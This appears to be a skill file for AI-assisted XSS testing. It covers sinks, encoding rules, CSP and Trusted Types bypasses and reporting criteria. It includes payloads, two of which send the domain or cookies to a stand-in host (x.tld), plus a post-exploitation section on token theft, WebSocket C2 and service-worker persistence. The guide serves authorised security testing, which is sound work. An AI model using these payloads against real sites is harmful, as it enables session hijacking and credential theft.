---
name: xss
description: XSS testing for reflected, stored, and DOM-based vectors, plus techniques that get past CSP
---

# XSS

Treat XSS as a context problem. Ask where a user-influenced string lands, which parser reads it, and what the app does. A string is safe only when it is encoded for the exact sink and still constrained at runtime by policy (CSP/Trusted Types).

## Where It Applies

Test reflected, stored, and DOM-based variants on web, mobile, and desktop. Sinks span HTML, attributes, URLs, JavaScript, CSS, SVG/MathML, Markdown, and PDF. Framework escape hatches belong in scope too: React/Vue/Angular/Svelte, template engines, and SSR/ISR pipelines. Assume CSP/Trusted Types, DOMPurify, and framework auto-escaping are present, then test past them.

## Injection Points

**Server-side rendering.** Template engines (Jinja/EJS/Handlebars), SSR frameworks, and email or PDF renderers all turn strings into markup.

**Client-side rendering.** Assignments to `innerHTML`/`outerHTML`/`insertAdjacentHTML` and template literals; `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, and Svelte `{@html}`.

**URL and DOM.** `location.hash`/`search`, `document.referrer`, base href, and `data-*` attributes.

**Events and handlers.** Handler attributes (`onerror`/`onload`/`onfocus`/`onclick`) and `javascript:` URLs.

**Beyond the page.** postMessage payloads, WebSocket messages, local/sessionStorage, IndexedDB.

**Files and metadata.** Image, SVG, and XML names, EXIF, and office documents processed on either side.

## Context Encoding Rules

| Context | Encoding rule |
|---|---|
| HTML text | escape `< > & " '` |
| Attribute value | encode `" ' < > &`, keep the attribute quoted, never leave it unquoted |
| URL/JS URL | encode and validate the scheme (allowlist https/mailto/tel), refuse javascript and data |
| JS string | escape quotes, backslashes, newlines; `JSON.stringify` preferred |
| CSS | do not inject into style at all; sanitize property names and values; watch `url()` and `expression()` |
| SVG/MathML | treat as active content; plenty of tags execute through onload or animation events |

## Core Flaws

### DOM XSS

A DOM bug starts with a source that a script reads and ends with a sink that turns the value into markup or code. Useful sources: `location.*` (hash/search), `document.referrer`, postMessage, storage, and service worker messages. Useful sinks: `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`, `setAttribute`, `setTimeout`/`setInterval` with strings, `eval`/`Function`, and `new Worker` with blob URLs.

**The shape of the bug**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

### Mutation XSS

Let the parser repair markup into something executable. Markup that reads as inert can be rebuilt through noscript handling or malformed tags:
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

### Template Injection

Templates that evaluate expressions on the server or in the client (legacy AngularJS, Handlebars helpers, lodash templates) turn data into code:
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

### CSP Bypass

Look for policies that are weaker than they appear: missing nonces or hashes, wildcards, `data:` or `blob:` permitted, inline event handlers permitted. Script gadgets help too, whether JSONP endpoints or libraries exposing function constructors. Import maps and modulepreload widen a lax policy, base tag injection redirects relative script URLs, and a dynamic module import from an allowed origin finishes the job.

### Trusted Types Bypass

Custom policies that return unsanitized strings are the direct route, and policy allowlists can be abused the same way. Sinks Trusted Types does not cover (CSS, URL handlers) give a foothold, then a gadget pivots from there.

## Polyglot Payloads

Keep one compact set tuned per context:
- **HTML node**: `<svg onload=alert(1)>`
- **Attr quoted**: `" autofocus onfocus=alert(1) x="`
- **Attr unquoted**: `onmouseover=alert(1)`
- **JS string**: `"-alert(1)-"`
- **URL**: `javascript:alert(1)`

## Framework-Specific

### React

`dangerouslySetInnerHTML` is the primary sink. Event handlers and URLs assigned from untrusted input come second. Bypasses usually arrive through a library that ships unsanitized HTML, or through a custom renderer that reaches for innerHTML.

### Vue

`v-html` and dynamic attribute bindings are the sinks. SSR hydration mismatches can re-interpret what was rendered.

### Angular

Legacy expression injection still exists before 1.6. Misused `$sce` trust APIs let attacker content through.

### Svelte

`{@html}` and dynamic attributes are the sinks.

### Markdown/Richtext

Renderers commonly pass HTML through, and plugins may switch raw HTML back on. Sanitize after rendering; forbid inline HTML or restrict it to a safe allowlist.

## Special Contexts

### Email

Most clients strip scripts while still permitting CSS and remote content. Use CSS/URL tricks only where they matter, and do not assume JS runs.

### PDF and Docs

PDF engines may execute JS inside annotations or links. Try `javascript:` inside links and submit actions.

### File Uploads

An SVG/HTML upload served as `text/html` or `image/svg+xml` executes inline. Check the content type and `Content-Disposition: attachment`, watch MIME mixing and sniffing bypasses, and make sure `X-Content-Type-Options: nosniff` is set.

## Post-Exploitation

Steal sessions and tokens with fetch/XHR rather than image beacons; the former is more reliable. For live control, run a WebSocket C2 with a tight command set. Persistence comes from service worker registration or re-injection through localStorage and a script gadget. Impact includes role hijack, CSRF chaining, internal port scanning via fetch, and credential-phishing overlays.

## Workflow

1. **Enumerate sources**: URL/query/hash/referrer, postMessage, storage, WebSocket, server JSON
2. **Trace to the sink**: follow the data flow from source to sink
3. **Classify the context**: HTML node, attribute, URL, script block, event handler, eval-like JS, CSS, SVG
4. **Weigh the defenses**: output encoding, sanitizer, CSP, Trusted Types, DOMPurify configuration
5. **Build payloads**: the smallest one per context, with encoding, whitespace, and casing variants
6. **Cross the channels**: REST, GraphQL, WebSocket, SSE, service workers

## Proving It

1. Show the minimal payload and the sink type it lands in, with DOM or network evidence from before and after.
2. Where behaviour differs by browser, prove execution there or explain the parser rule responsible.
3. Break the defence that was claimed (sanitizer settings, CSP, Trusted Types) and attach the proof.
4. Describe impact beyond `alert`: what data left, which action ran, what persisted.

## Not a Finding

Reflected content that is encoded safely for its context. A CSP with nonces or hashes and no room for inline code or handlers. Trusted Types enforced on the sinks, or DOMPurify in strict mode with URI allowlists. Scriptable contexts switched off, with no HTML pass-through and safe URL schemes enforced.

## Consequences

Sessions get hijacked and credentials get stolen. Token exfiltration leads to account takeover. Chaining CSRF turns a read into a state-changing action. Malware distribution and phishing follow. Service workers make the compromise last.

## Field Notes

1. Classify the context before trying a single payload.
2. Log sink usage from inside the DOM; you will find flows you did not predict.
3. Keep a small payload set per context and vary encodings as you iterate.
4. Read the configuration and run negative tests to validate defences.
5. Build PoCs around impact (exfiltration, a CSRF chain), not around alert boxes.
6. Test SVG/MathML separately and treat it as active content.
7. Repeat the test under other transports and render paths (SSR vs CSR vs hydration).
8. Treat CSP/Trusted Types as a feature to attack: violate the policy, then read the violation reports.

## Closing

Context and sink decide whether code runs. Encode for the exact context, enforce policy at runtime with CSP/Trusted Types, and validate every alternative render path. A small payload with strong evidence beats a catalogue of payloads.
